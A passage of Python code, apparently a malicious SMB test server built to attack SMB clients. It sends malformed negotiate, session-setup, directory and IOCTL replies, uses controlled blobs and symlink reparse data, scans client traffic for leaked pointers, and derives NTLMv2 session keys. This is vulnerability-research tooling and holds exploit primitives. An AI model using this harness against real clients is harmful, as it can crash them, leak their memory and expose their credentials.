        next_entry_offset=second_next_entry_offset,
        file_name_len=second_file_name_len,
        actual_len=second_actual_len,
        pad_to_next=pad_to_next,
        file_size=file_size,
        file_attrs=file_attrs,
        file_id=file_id,
    )
    return first + second


def query_directory_response(
    message_id,
    session_id,
    tree_id,
    name=".",
    entry_count=1,
    second_name="..",
    struct_size=9,
    declared_len=None,
    data_override=None,
    next_entry_offset=0,
    second_next_entry_offset=0,
    file_name_len=None,
    second_file_name_len=None,
    actual_len=0,
    second_actual_len=0,
    pad_to_next=False,
    align_first_to_next=True,
    file_size=0,
    file_attrs=0x10,
    file_id=1,
):
    data = query_directory_entries(
        entry_count=entry_count,
        first_name=name,
        second_name=second_name,
        next_entry_offset=next_entry_offset,
        second_next_entry_offset=second_next_entry_offset,
        file_name_len=file_name_len,
        second_file_name_len=second_file_name_len,
        actual_len=actual_len,
        second_actual_len=second_actual_len,
        pad_to_next=pad_to_next,
        align_first_to_next=align_first_to_next,
        file_size=file_size,
        file_attrs=file_attrs,
        file_id=file_id,
    )
    if data_override is not None:
        data = data_override
    fixed = struct.pack("<HHI", struct_size, 64 + 8, len(data) if declared_len is None else declared_len)
    return smb2_header(SMB2_QUERY_DIRECTORY, message_id, session_id=session_id, tree_id=tree_id) + fixed + data


def error_response(command, message_id, status, session_id=0, tree_id=0):
    fixed = struct.pack("<HBBI", 9, 0, 0, 0)
    return smb2_header(command, message_id, status=status, session_id=session_id, tree_id=tree_id) + fixed


def parse_smb1_dialects(payload):
    if not payload.startswith(b"\xffSMB") or len(payload) < 37:
        return []
    data = payload[36:]
    dialects = []
    for part in data.split(b"\x02"):
        if not part:
            continue
        name = part.split(b"\x00", 1)[0]
        if name:
            dialects.append(name.decode("latin1", "replace"))
    return dialects


def parse_smb2_header(payload):
    if len(payload) < 64 or not payload.startswith(b"\xfeSMB"):
        return None
    return {
        "status": struct.unpack_from("<I", payload, 8)[0],
        "command": struct.unpack_from("<H", payload, 12)[0],
        "flags": struct.unpack_from("<I", payload, 16)[0],
        "next_command": struct.unpack_from("<I", payload, 20)[0],
        "message_id": struct.unpack_from("<Q", payload, 24)[0],
        "tree_id": struct.unpack_from("<I", payload, 36)[0],
        "session_id": struct.unpack_from("<Q", payload, 40)[0],
    }


def split_smb2_messages(payload):
    messages = []
    pos = 0
    while pos + 64 <= len(payload):
        hdr = parse_smb2_header(payload[pos:])
        if not hdr:
            break
        next_command = hdr["next_command"]
        end = pos + next_command if next_command else len(payload)
        if end > len(payload) or end <= pos:
            end = len(payload)
        messages.append(payload[pos:end])
        if not next_command:
            break
        pos += next_command
    return messages


def parse_negotiate_contexts(payload, offset, count):
    contexts = []
    pos = offset
    for _ in range(count):
        if pos + 8 > len(payload):
            break
        context_type, data_len = struct.unpack_from("<HH", payload, pos)
        data_off = pos + 8
        data_end = min(len(payload), data_off + data_len)
        contexts.append(
            {
                "type": context_type,
                "data_len": data_len,
                "head": payload[data_off:data_end][:32].hex(),
            }
        )
        pos = align8(data_off + data_len)
    return contexts


def parse_smb2_negotiate_request(payload):
    if len(payload) < 100 or not payload.startswith(b"\xfeSMB"):
        return None
    fixed = 64
    dialect_count = struct.unpack_from("<H", payload, fixed + 2)[0]
    security_mode = struct.unpack_from("<H", payload, fixed + 4)[0]
    capabilities = struct.unpack_from("<I", payload, fixed + 8)[0]
    client_guid = payload[fixed + 12 : fixed + 28].hex()
    context_offset = struct.unpack_from("<I", payload, fixed + 28)[0]
    context_count = struct.unpack_from("<H", payload, fixed + 32)[0]
    dialects_off = fixed + 36
    dialects = []
    for i in range(dialect_count):
        off = dialects_off + (i * 2)
        if off + 2 > len(payload):
            break
        dialects.append(struct.unpack_from("<H", payload, off)[0])
    contexts = []
    if context_offset and context_count:
        contexts = parse_negotiate_contexts(payload, context_offset, context_count)
    return {
        "dialects": dialects,
        "security_mode": security_mode,
        "capabilities": capabilities,
        "client_guid": client_guid,
        "context_offset": context_offset,
        "context_count": context_count,
        "contexts": contexts,
    }


def parse_session_setup(payload):
    if len(payload) < 88:
        return {
            "struct_size": 0,
            "flags": 0,
            "security_mode": 0,
            "capabilities": 0,
            "channel": 0,
            "sec_off": 0,
            "sec_len": 0,
            "prev_session_id": 0,
            "blob": b"",
            "available": 0,
        }
    struct_size = struct.unpack_from("<H", payload, 64)[0]
    flags = payload[66]
    security_mode = payload[67]
    capabilities = struct.unpack_from("<I", payload, 68)[0]
    channel = struct.unpack_from("<I", payload, 72)[0]
    sec_off = struct.unpack_from("<H", payload, 76)[0]
    sec_len = struct.unpack_from("<H", payload, 78)[0]
    prev_session_id = struct.unpack_from("<Q", payload, 80)[0]
    if sec_off >= len(payload):
        blob = b""
        available = 0
    else:
        available = min(len(payload) - sec_off, sec_len)
        blob = payload[sec_off : sec_off + available]
    return {
        "struct_size": struct_size,
        "flags": flags,
        "security_mode": security_mode,
        "capabilities": capabilities,
        "channel": channel,
        "sec_off": sec_off,
        "sec_len": sec_len,
        "prev_session_id": prev_session_id,
        "blob": blob,
        "available": available,
    }


def parse_session_setup_blob(payload):
    return parse_session_setup(payload)["blob"]


def hex_preview(data, head_len=160, tail_len=64):
    head = data[:head_len].hex()
    if len(data) <= head_len or tail_len <= 0:
        return f"head={head}"
    tail = data[-tail_len:].hex()
    return f"head={head} tail={tail}"


def scan_markers(data, limit=16):
    markers = [b"WIBBLE", b"SKYNECP", b"NTLMSSP\x00", b"testuser", b"cifs", b"rumpus"]
    hits = []
    for marker in markers:
        pos = data.find(marker)
        while pos >= 0 and len(hits) < limit:
            hits.append(f"{marker.decode('latin1', 'replace')}@{pos:#x}")
            pos = data.find(marker, pos + 1)
    return hits


def scan_pointer_words(data, limit=16):
    hits = []
    end = max(0, len(data) - 7)
    for off in range(0, end, 8):
        word = struct.unpack_from("<Q", data, off)[0]
        if (word & 0xFFFF000000000000) == 0xFFFF000000000000:
            hits.append(f"{off:#x}:{word:#018x}")
        elif 0x0000000100000000 <= word <= 0x00007FFFFFFFFFFF:
            hits.append(f"{off:#x}:{word:#018x}")
        if len(hits) >= limit:
            break
    return hits


def describe_scan(label, data):
    marker_hits = scan_markers(data)
    ptr_hits = scan_pointer_words(data)
    if not marker_hits and not ptr_hits:
        return f"{label}: markers=[] ptrs=[]"
    return f"{label}: markers={marker_hits} ptrs={ptr_hits}"


def extract_ntlm_message(blob):
    pos = blob.find(b"NTLMSSP\x00")
    if pos < 0:
        return b""
    return blob[pos:]


def secbuf(data, off):
    if off + 8 > len(data):
        return b""
    length, _max_len, buf_off = struct.unpack_from("<HHI", data, off)
    if buf_off + length > len(data):
        return b""
    return data[buf_off : buf_off + length]


def secbuf_info(data, off):
    if off + 8 > len(data):
        return {"length": 0, "max": 0, "offset": 0, "valid": False, "head": ""}
    length, max_len, buf_off = struct.unpack_from("<HHI", data, off)
    valid = buf_off + length <= len(data)
    head = data[buf_off : min(len(data), buf_off + min(length, 16))].hex() if valid else ""
    return {"length": length, "max": max_len, "offset": buf_off, "valid": valid, "head": head}


def ntlm_secbuf_summary(msg):
    names = [
        ("lm", 12),
        ("nt", 20),
        ("domain", 28),
        ("user", 36),
        ("workstation", 44),
        ("session_key", 52),
    ]
    parts = []
    for name, off in names:
        info = secbuf_info(msg, off)
        parts.append(
            f"{name}=len:{info['length']}/max:{info['max']}/off:{info['offset']:#x}/"
            f"valid:{int(info['valid'])}/head:{info['head']}"
        )
    return " ".join(parts)


def ntowfv2(password, username, domain):
    md4 = MD4.new()
    md4.update(password.encode("utf-16le"))
    nthash = md4.digest()
    ident = username.upper().encode("utf-16le") + domain.encode("utf-16le")
    return hmac.new(nthash, ident, hashlib.md5).digest()


def ntlmv2_session_keys_from_type3(blob, password, challenge):
    msg = extract_ntlm_message(blob)
    if len(msg) < 64 or not msg.startswith(b"NTLMSSP\x00") or struct.unpack_from("<I", msg, 8)[0] != 3:
        return None
    nt_response = secbuf(msg, 20)
    domain = secbuf(msg, 28).decode("utf-16le", "replace")
    user = secbuf(msg, 36).decode("utf-16le", "replace")
    workstation = secbuf(msg, 44).decode("utf-16le", "replace")
    encrypted_random_session_key = secbuf(msg, 52)
    flags = struct.unpack_from("<I", msg, 60)[0]
    version = msg[64:72].hex() if len(msg) >= 72 else ""
    mic = msg[72:88].hex() if len(msg) >= 88 else ""
    print(
        f"[*] NTLMv2 type3 layout len={len(msg)} {ntlm_secbuf_summary(msg)} "
        f"version={version} mic={mic}",
        flush=True,
    )
    if len(nt_response) < 16:
        print("[!] NTLMv2 type3 missing NT response", flush=True)
        return None
    nt_proof = nt_response[:16]
    nt_blob = nt_response[16:]
    response_key = ntowfv2(password, user, domain)
    expected = hmac.new(response_key, challenge + nt_blob, hashlib.md5).digest()
    if expected != nt_proof:
        print(
            "[!] NTLMv2 proof mismatch "
            f"user={user!r} domain={domain!r} flags={flags:#x}",
            flush=True,
        )
    session_base_key = hmac.new(response_key, nt_proof, hashlib.md5).digest()
    if flags & 0x40000000 and encrypted_random_session_key:
        session_key = ARC4.new(session_base_key).decrypt(encrypted_random_session_key)
    else:
        session_key = session_base_key
    print(
        f"[*] NTLMv2 session key user={user!r} domain={domain!r} "
        f"workstation={workstation!r} flags={flags:#x} key_exch={int(bool(flags & 0x40000000))} "
        f"exported={session_key.hex()} base={session_base_key.hex()} "
        f"encrypted_random={encrypted_random_session_key.hex()} response_key={response_key.hex()}",
        flush=True,
    )
    return {
        "exported": session_key,
        "base": session_base_key,
        "response": response_key,
        "encrypted-random": encrypted_random_session_key,
    }


def log_ntlm_mic_candidates(type1, type2, type3, session_keys, conn_idx):
    if not type1 or not type2 or len(type3) < 88:
        return
    payload_offsets = []
    for off in (12, 20, 28, 36, 44, 52):
        if off + 8 <= len(type3):
            _length, _max_len, buf_off = struct.unpack_from("<HHI", type3, off)
            payload_offsets.append(buf_off)
    if not payload_offsets or min(payload_offsets) < 88:
        return
    expected = type3[72:88]
    mic_input = bytearray(type3)
    mic_input[72:88] = b"\x00" * 16
    for key_name, key in session_keys.items():
        if not key:
            continue
        actual = hmac.new(key, type1 + type2 + bytes(mic_input), hashlib.md5).digest()
        print(
            f"[*] conn[{conn_idx}] NTLM MIC key={key_name} ok={actual == expected} "
            f"expected={expected.hex()} actual={actual.hex()}",
            flush=True,
        )


def parse_tree_connect_path(payload):
    if len(payload) < 72:
        return ""
    path_off = struct.unpack_from("<H", payload, 68)[0]
    path_len = struct.unpack_from("<H", payload, 70)[0]
    if path_off >= len(payload):
        return ""
    raw = payload[path_off : min(len(payload), path_off + path_len)]
    return raw.decode("utf-16le", "replace")


def parse_create_name(payload):
    if len(payload) < 112:
        return ""
    name_off = struct.unpack_from("<H", payload, 108)[0]
    name_len = struct.unpack_from("<H", payload, 110)[0]
    if name_len == 0 or name_off >= len(payload):
        return ""
    raw = payload[name_off : min(len(payload), name_off + name_len)]
    return raw.decode("utf-16le", "replace")


def parse_create_request(payload):
    if len(payload) < 120:
        return {"name": "", "contexts": []}
    name_off = struct.unpack_from("<H", payload, 108)[0]
    name_len = struct.unpack_from("<H", payload, 110)[0]
    ctx_off = struct.unpack_from("<I", payload, 112)[0]
    ctx_len = struct.unpack_from("<I", payload, 116)[0]
    info = {
        "oplock": payload[67],
        "impersonation": struct.unpack_from("<I", payload, 68)[0],
        "desired_access": struct.unpack_from("<I", payload, 88)[0],
        "file_attrs": struct.unpack_from("<I", payload, 92)[0],
        "share_access": struct.unpack_from("<I", payload, 96)[0],
        "disposition": struct.unpack_from("<I", payload, 100)[0],
        "options": struct.unpack_from("<I", payload, 104)[0],
        "name": "",
        "name_len": name_len,
        "ctx_len": ctx_len,
        "contexts": [],
    }
    if name_len and name_off < len(payload):
        raw = payload[name_off : min(len(payload), name_off + name_len)]
        info["name"] = raw.decode("utf-16le", "replace")
    if ctx_off and ctx_len and ctx_off < len(payload):
        end = min(len(payload), ctx_off + ctx_len)
        pos = ctx_off
        while pos + 16 <= end:
            next_offset = struct.unpack_from("<I", payload, pos)[0]
            name_offset = struct.unpack_from("<H", payload, pos + 4)[0]
            name_length = struct.unpack_from("<H", payload, pos + 6)[0]
            data_offset = struct.unpack_from("<H", payload, pos + 10)[0]
            data_length = struct.unpack_from("<I", payload, pos + 12)[0]
            name_start = pos + name_offset
            data_start = pos + data_offset
            name = payload[name_start : min(end, name_start + name_length)]
            data = payload[data_start : min(end, data_start + data_length)]
            info["contexts"].append(
                {
                    "name": name.decode("latin1", "replace"),
                    "name_hex": name.hex(),
                    "data_len": data_length,
                    "data_head": data[:64].hex(),
                }
            )
            if not next_offset:
                break
            pos += next_offset
    return info


def parse_query_info(payload):
    if len(payload) < 104:
        return {"info_type": 0, "info_class": 0, "output_len": 0, "additional": 0, "flags": 0, "file_id": ""}
    return {
        "info_type": payload[66],
        "info_class": payload[67],
        "output_len": struct.unpack_from("<I", payload, 68)[0],
        "additional": struct.unpack_from("<I", payload, 80)[0],
        "flags": struct.unpack_from("<I", payload, 84)[0],
        "file_id": payload[88:104].hex(),
    }


def parse_ioctl(payload):
    if len(payload) < 120:
        return {
            "ctl_code": 0,
            "input_count": 0,
            "input_data": b"",
            "output_count": 0,
            "flags": 0,
            "file_id": b"\x00" * 16,
        }
    input_offset = struct.unpack_from("<I", payload, 88)[0]
    input_count = struct.unpack_from("<I", payload, 92)[0]
    input_data = b""
    if input_offset and input_count and input_offset < len(payload):
        input_data = payload[input_offset : min(len(payload), input_offset + input_count)]
    return {
        "ctl_code": struct.unpack_from("<I", payload, 68)[0],
        "file_id": payload[72:88],
        "input_count": input_count,
        "input_data": input_data,
        "output_count": struct.unpack_from("<I", payload, 104)[0],
        "max_output": struct.unpack_from("<I", payload, 108)[0],
        "flags": struct.unpack_from("<I", payload, 112)[0],
    }


def parse_query_directory(payload):
    if len(payload) < 96:
        return {"class": 0, "flags": 0, "file_index": 0, "output_len": 0, "file_id": "", "pattern": ""}
    name_off = struct.unpack_from("<H", payload, 88)[0]
    name_len = struct.unpack_from("<H", payload, 90)[0]
    raw = b""
    if name_len and name_off < len(payload):
        raw = payload[name_off : min(len(payload), name_off + name_len)]
    return {
        "class": payload[66],
        "flags": payload[67],
        "file_index": struct.unpack_from("<I", payload, 68)[0],
        "output_len": struct.unpack_from("<I", payload, 92)[0],
        "file_id": payload[72:88].hex(),
        "name_off": name_off,
        "name_len": name_len,
        "name_raw": raw,
        "pattern": raw.decode("utf-16le", "replace") if raw else "",
    }


def build_reparse_symlink_blob(target):
    # REPARSE_DATA_BUFFER (SYMLINK) with Substitute + Print names.
    substitute = f"\\\\??\\\\{target}".encode("utf-16le")
    printable = target.encode("utf-16le")
    path_buf = substitute + printable
    substitute_off = 0
    substitute_len = len(substitute)
    print_off = len(substitute)
    print_len = len(printable)
    symlink_flags = 0
    reparse_data_len = 12 + len(path_buf)
    return struct.pack(
        "<IHHHHHHI",
        0xA000000C,  # IO_REPARSE_TAG_SYMLINK
        reparse_data_len,
        0,
        substitute_off,
        substitute_len,
        print_off,
        print_len,
        symlink_flags,
    ) + path_buf


def blob_from_arg(value):
    if value == "empty":
        return b""
    if value == "junk":
        return b"\x60\x06\x06\x2b\x06\x01\x05\x05\x02\xa0\x00"
    if value == "spnego-ntlm":
        return SPNEGO_NTLM
    if value == "spnego-krb5-ntlm":
        return SPNEGO_KRB5_NTLM
    if value == "spnego-ntlm-challenge":
        return spnego_ntlm_challenge()
    if value == "spnego-ntlm-challenge-request-mic":
        return spnego_ntlm_challenge(neg_state_value=3)
    if value == "spnego-ntlm-challenge-complete":
        return spnego_ntlm_challenge(neg_state_value=0)
    if value == "spnego-complete":
        return spnego_complete()
    if value.startswith("repeat:"):
        _tag, size_s, byte_s = value.split(":", 2)
        return bytes([int(byte_s, 0) & 0xFF]) * int(size_s, 0)
    if value.startswith("prefixpad:"):
        _tag, hex_s, size_s, byte_s = value.split(":", 3)
        prefix = binascii.unhexlify(hex_s.replace(" ", ""))
        size = int(size_s, 0)
        if len(prefix) > size:
            raise ValueError("prefixpad prefix longer than requested size")
        return prefix + (bytes([int(byte_s, 0) & 0xFF]) * (size - len(prefix)))
    if value.startswith("placepad:"):
        _tag, off_s, hex_s, size_s, byte_s = value.split(":", 4)
        offset = int(off_s, 0)
        blob = binascii.unhexlify(hex_s.replace(" ", ""))
        size = int(size_s, 0)
        if size < 0 or size > 0x400000:
            raise ValueError("placepad size must be in [0, 0x400000]")
        if offset < 0 or offset > size:
            raise ValueError("placepad offset must be within requested size")
        if offset + len(blob) > size:
            raise ValueError("placepad blob extends past requested size")
        out = bytearray([int(byte_s, 0) & 0xFF]) * size
        out[offset : offset + len(blob)] = blob
        return bytes(out)
    if value.startswith("pattern:"):
        _tag, hex_s, size_s = value.split(":", 2)
        pattern = binascii.unhexlify(hex_s.replace(" ", ""))
        size = int(size_s, 0)
        if not pattern:
            raise ValueError("pattern must not be empty")
        if size < 0 or size > 0x400000:
            raise ValueError("pattern size must be in [0, 0x400000]")
        return (pattern * ((size + len(pattern) - 1) // len(pattern)))[:size]
    if value.startswith("offset-pattern:"):
        _tag, hex_s, size_s, stride_s = value.split(":", 3)
        magic = binascii.unhexlify(hex_s.replace(" ", ""))
        size = int(size_s, 0)
        stride = int(stride_s, 0)
        if not magic:
            raise ValueError("offset-pattern magic must not be empty")
        if size < 0 or size > 0x400000:
            raise ValueError("offset-pattern size must be in [0, 0x400000]")
        if stride < len(magic) + 8 or stride > 0x10000:
            raise ValueError("offset-pattern stride must fit magic plus two uint32s")
        buf = bytearray(size)
        for off in range(0, size, stride):
            chunk_len = min(stride, size - off)
            record = magic + struct.pack("<II", off, off ^ 0xFFFFFFFF)
            buf[off : off + min(chunk_len, len(record))] = record[:chunk_len]
        return bytes(buf)
    if value.startswith("rand:"):
        _tag, size_s = value.split(":", 1)
        size = int(size_s, 0)
        if size < 0 or size > 0x400000:
            raise ValueError("rand size must be in [0, 0x400000]")
        return os.urandom(size)
    if value.startswith("reparse-symlink:"):
        _tag, target = value.split(":", 1)
        if not target:
            raise ValueError("reparse-symlink target is empty")
        return build_reparse_symlink_blob(target)
    return binascii.unhexlify(value.replace(":", "").replace(" ", ""))


def smb1_header(command, status=0, flags=0x98, flags2=0xC843, tid=0, pid=0xFFFF, uid=0, mid=1):
    return struct.pack(
        "<4sBIBHH8sHHHHH",
        b"\xffSMB",
        command,
        status,
        flags,
        flags2,
        0,
        b"\x00" * 8,
        0,
        tid,
        pid,
        uid,
        mid,
    )


def smb1_negotiate_response(dialect_index=0):
    # Minimal NT LM 0.12 negotiate response. This is only a fallback probe to
    # see whether the client advances past negotiate when SMB2 direct response
    # is rejected.
    params = struct.pack(
        "<H B H H I I I I I Q H",
        dialect_index,
        0x03,
        1,
        1,
        0x1104,
        0x100000,
        0,
        0,
        0,
        filetime_now(),
        0,
    )
    return smb1_header(0x72) + bytes([len(params) // 2]) + params + struct.pack("<H", 0)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--listen", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=1445)
    ap.add_argument("--dialect", default="0x0202")
    ap.add_argument("--smb1-dialect", default="0x02ff")
    ap.add_argument("--security-mode", default="0x0001")
    ap.add_argument("--capabilities", default="0x47")
    ap.add_argument("--negotiate-blob", default="spnego-krb5-ntlm")
    ap.add_argument(
        "--negotiate-blob-alt",
        default="",
        help="If set, use this --negotiate-blob syntax for connection indexes in the configured range.",
    )
    ap.add_argument("--negotiate-blob-alt-conn-min", type=int, default=1)
    ap.add_argument("--negotiate-blob-alt-conn-max", type=int, default=-1)
    ap.add_argument(
        "--negotiate-trailer-hex",
        default="",
        help="Append raw bytes after SMB2 negotiate replies without changing response fields.",
    )
    ap.add_argument("--negotiate-trailer-conn-min", type=int, default=0)
    ap.add_argument("--negotiate-trailer-conn-max", type=int, default=-1)
    ap.add_argument("--ntlm-flags", default="0x628a8215")
    ap.add_argument("--ntlm-password", default="tester")
    ap.add_argument(
        "--ntlm-target-info",
        choices=["basic", "rich"],
        default="basic",
        help="TargetInfo AV_PAIR set for generated NTLM challenges.",
    )
    ap.add_argument(
        "--ntlm-av-target-name",
        default="cifs/192.168.64.1",
        help="MsvAvTargetName value used by --ntlm-target-info rich.",
    )
    ap.add_argument("--ntlm-success-blob", default="empty")
    ap.add_argument(
        "--ntlm-challenge-blob",
        default="",
        help="If set, override the first NTLM SessionSetup MORE blob; uses --session-blob syntax.",
    )
    ap.add_argument(
        "--ntlm-challenge-counts",
        default="",
        help="Comma-separated SessionSetup counts that should receive an NTLM challenge in addition to count 1.",
    )
    ap.add_argument(
        "--ntlm-challenge-blob-alt",
        default="",
        help="If set, override first NTLM challenge replies on connection indexes at or above --ntlm-challenge-blob-conn-min.",
    )
    ap.add_argument("--ntlm-challenge-blob-conn-min", type=int, default=1)
    ap.add_argument(
        "--ntlm-challenge-trailer-hex",
        default="",
        help="Append raw bytes after the first NTLM challenge SessionSetup reply without changing its declared blob length.",
    )
    ap.add_argument("--ntlm-challenge-trailer-conn-min", type=int, default=0)
    ap.add_argument("--ntlm-challenge-trailer-conn-max", type=int, default=-1)
    ap.add_argument(
        "--ntlm-success-blob-alt",
        default="",
        help="If set, use this --ntlm-success-blob syntax for NTLM success replies on connection indexes at or above --ntlm-success-blob-conn-min.",
    )
    ap.add_argument("--ntlm-success-blob-conn-min", type=int, default=1)
    ap.add_argument(
        "--ntlm-final-status-alt",
        choices=["", "success", "more", "logon-failure"],
        default="",
        help="Override the post-Type3 NTLM SessionSetup status on connection indexes at or above --ntlm-success-blob-conn-min.",
    )
    ap.add_argument("--session-status", choices=["more", "success", "logon-failure", "ntlm"], default="more")
    ap.add_argument("--session-blob", default="junk")
    ap.add_argument("--session-blob-seq", default="", help="Comma-separated per-SessionSetup blobs; entries use --session-blob syntax.")
    ap.add_argument("--session-flags", default="0x0")
    ap.add_argument("--credit-response", type=int, default=1)
    ap.add_argument("--no-sign-responses", action="store_true")
    ap.add_argument(
        "--signing-key-filter",
        default="",
        help="Substring used to select one SMB3 signing key candidate; empty selects the first candidate.",
    )
    ap.add_argument(
        "--sign-session-setup-conn-min",
        type=int,
        default=-1,
        help="Sign SMB2 SessionSetup responses on connection indexes at or above this value; -1 preserves the default unsigned SessionSetup replies.",
    )
    ap.add_argument(
        "--sign-session-setup-use-primary",
        action="store_true",
        help="When signing SessionSetup responses, reuse the primary connection's selected signing key if available.",
    )
    ap.add_argument(
        "--bad-session-struct-after",
        type=int,
        default=-1,
        help="Return an illegal SMB2 SessionSetup struct size after this many SessionSetup requests.",
    )
    ap.add_argument(
        "--bad-session-struct-conn-min",
        type=int,
        default=0,
        help="Only apply --bad-session-struct-after on connection indexes at or above this value.",
    )
    ap.add_argument(
        "--short-session-blob-after",
        type=int,
        default=-1,
        help="After this many SessionSetup requests, declare a larger security blob than is present.",
    )
    ap.add_argument(
        "--short-session-blob-conn-min",
        type=int,
        default=0,
        help="Only apply --short-session-blob-after on connection indexes at or above this value.",
    )
    ap.add_argument(
        "--short-session-blob-conn-max",
        type=int,
        default=-1,
        help="Only apply --short-session-blob-after on connection indexes at or below this value; -1 means no upper bound.",
    )
    ap.add_argument(
        "--short-session-blob-count-max",
        type=int,
        default=-1,
        help="Only apply --short-session-blob-after up to this SessionSetup count; -1 means no upper bound.",
    )
    ap.add_argument("--short-session-declared-len", default="0x1000")
    ap.add_argument(
        "--session-trailer-hex",
        default="",
        help="Append raw bytes after the SessionSetup blob when short-session mutation applies.",
    )
    ap.add_argument(
        "--session-post-nbt-trailer-hex",
        default="",
        help="Append raw bytes after the NBT frame when short-session mutation applies; not included in the NBT length.",
    )
    ap.add_argument(
        "--delay-session-response-after",
        type=int,
        default=-1,
        help="After this many SessionSetup requests, sleep before sending the response.",
    )
    ap.add_argument(
        "--delay-session-response-conn-min",
        type=int,
        default=0,
        help="Only delay SessionSetup responses on connection indexes at or above this value.",
    )
    ap.add_argument(
        "--delay-session-response-conn-max",
        type=int,
        default=-1,
        help="Only delay SessionSetup responses on connection indexes at or below this value; -1 means no upper bound.",
    )
    ap.add_argument(
        "--delay-session-response-seconds",
        type=float,
        default=0.0,
        help="Delay duration used with --delay-session-response-after.",
    )
    ap.add_argument(
        "--delay-query-interface-seconds",
        type=float,
        default=0.0,
        help="Sleep before replying to FSCTL_QUERY_NETWORK_INTERFACE_INFO.",
    )
    ap.add_argument(
        "--server-interface-count",
        type=int,
        default=1,
        help="Number of FSCTL_QUERY_NETWORK_INTERFACE_INFO records to return.",
    )
    ap.add_argument(
        "--server-interface-distinct-addr",
        action="store_true",
        help="Use incrementing IPv4 addresses instead of repeating the server address.",
    )
    ap.add_argument(
        "--server-interface-inc-ip",
        action="store_true",
        help="Alias for --server-interface-distinct-addr.",
    )
    ap.add_argument(
        "--server-interface-next-offset",
        default="152",
        help="Next field for non-final FSCTL_QUERY_NETWORK_INTERFACE_INFO records.",
    )
    ap.add_argument(
        "--server-interface-last-next-offset",
        default="0",
        help="Next field for the final FSCTL_QUERY_NETWORK_INTERFACE_INFO record.",
    )
    ap.add_argument(
        "--server-interface-poke",
        default="",
        help="Comma-separated absolute payload byte patches as offset:hex.",
    )
    ap.add_argument(
        "--ioctl-data-code",
        default="",
        help="Comma-separated FSCTL codes that should receive --ioctl-data-blob as output.",
    )
    ap.add_argument(
        "--ioctl-data-blob",
        default="",
        help="Controlled output blob for --ioctl-data-code; uses --session-blob syntax.",
    )
    ap.add_argument(
        "--ioctl-data-map",
        default="",
        help="Per-code controlled output map as CODE=BLOB,CODE=BLOB using --session-blob syntax.",
    )
    ap.add_argument(
        "--ioctl-data-seq",
        default="",
        help="Per-request-code output blob sequence as REQUEST=FIRST|SECOND using --session-blob syntax.",
    )
    ap.add_argument(
        "--ioctl-response-ctl-code",
        default="",
        help="Override SMB2 IOCTL response CtlCode for all IOCTL replies.",
    )
    ap.add_argument(
        "--ioctl-response-ctl-map",
        default="",
        help="Per-request-code response CtlCode override map as REQUEST=RESPONSE,REQUEST=RESPONSE.",
    )
    ap.add_argument(
        "--ioctl-response-ctl-seq",
        default="",
        help="Per-request-code response CtlCode sequence as REQUEST=FIRST|SECOND,REQUEST=FIRST|SECOND.",
    )
    ap.add_argument(
        "--ioctl-status-map",
        default="",
        help="Per-request-code SMB2 header Status override map as REQUEST=STATUS,REQUEST=STATUS.",
    )
    ap.add_argument(
        "--ioctl-status-seq",
        default="",
        help="Per-request-code SMB2 header Status sequence as REQUEST=FIRST|SECOND,REQUEST=FIRST|SECOND.",
    )
    ap.add_argument(
        "--ioctl-delay-seq",
        default="",
        help="Per-request-code response delay sequence in seconds as REQUEST=FIRST|SECOND.",
    )
    ap.add_argument(
        "--ioctl-trigger-udp-seq",
        default="",
        help="Per-request-code UDP trigger-port sequence as REQUEST=PORT|PORT; 0 disables an occurrence.",
    )
    ap.add_argument(
        "--ioctl-trigger-udp-payload",
        default="4f524e494154524947",
        help="Payload sent by --ioctl-trigger-udp-seq, using --session-blob syntax.",
    )
    ap.add_argument(
        "--ioctl-output-offset",
        default="",
        help="Override SMB2 IOCTL OutputOffset for controlled-data replies.",
    )
    ap.add_argument(
        "--ioctl-output-offset-map",
        default="",
        help="Per-request-code OutputOffset override map as CODE=OFFSET,CODE=OFFSET.",
    )
    ap.add_argument(
        "--ioctl-output-count",
        default="",
        help="Override SMB2 IOCTL OutputCount for controlled-data replies.",
    )
    ap.add_argument(
        "--ioctl-output-count-map",
        default="",
        help="Per-request-code OutputCount override map as CODE=COUNT,CODE=COUNT.",
    )
    ap.add_argument(
        "--ioctl-output-count-seq",
        default="",
        help="Per-request-code OutputCount sequence as REQUEST=FIRST|SECOND.",
    )
    ap.add_argument(
        "--ioctl-output-pad-byte",
        default="0x50",
        help="Pad byte used when --ioctl-output-offset is beyond the normal 112-byte offset.",
    )
    ap.add_argument(
        "--ioctl-output-pad-prefix-map",
        default="",
        help=(
            "Per-request-code pad prefix bytes as CODE=BLOB,CODE=BLOB (BLOB uses --session-blob syntax); "
            "applied before --ioctl-output-pad-byte fill when offset > 112."
        ),
    )
    ap.add_argument("--close-after-command", type=int, default=-1)
    ap.add_argument("--close-after-command-count", type=int, default=1)
    ap.add_argument("--close-after-conn-min", type=int, default=0)
    ap.add_argument("--close-after-conn-max", type=int, default=-1)
    ap.add_argument("--bad-query-info-struct-after", type=int, default=-1)
    ap.add_argument("--bad-query-dir-struct-after", type=int, default=-1)
    ap.add_argument("--short-query-dir-after", type=int, default=-1)
    ap.add_argument("--short-query-dir-declared-len", default="0x1000")
    ap.add_argument("--query-dir-declared-len", default="")
    ap.add_argument("--query-dir-entry-count", type=int, default=1)
    ap.add_argument("--query-dir-name", default=".")
    ap.add_argument("--query-dir-second-name", default="..")
    ap.add_argument("--query-dir-next-offset", default="0")
    ap.add_argument("--query-dir-second-next-offset", default="0")
    ap.add_argument("--query-dir-actual-len", default="0")
    ap.add_argument("--query-dir-second-actual-len", default="0")
    ap.add_argument("--query-dir-file-name-len", default="")
    ap.add_argument("--query-dir-second-file-name-len", default="")
    ap.add_argument("--query-dir-pad-to-next", action="store_true")
    ap.add_argument("--query-dir-no-align-first-next", action="store_true")
    ap.add_argument("--increment-file-ids", action="store_true")
    ap.add_argument("--nonroot-file-size", default="0")
    ap.add_argument("--nonroot-file-attrs", default="0x80")
    ap.add_argument("--force-smb1", action="store_true")
    ap.add_argument("--no-negotiate-contexts", action="store_true")
    ap.add_argument("--max-conns", type=int, default=4)
    ap.add_argument("--keep-listening-after-idle", action="store_true")
    ap.add_argument("--timeout", type=float, default=20.0)
    ap.add_argument(
        "--bad-mxac-after",
        type=int,
        default=-1,
        help="Return an illegal 4-byte MxAc create-context response after this many CREATE requests.",
    )
    ap.add_argument("--aapl-reply-bitmap", default="0x3")
    ap.add_argument("--aapl-server-caps", default="0x7")
    ap.add_argument("--aapl-volume-caps", default="0x3f")
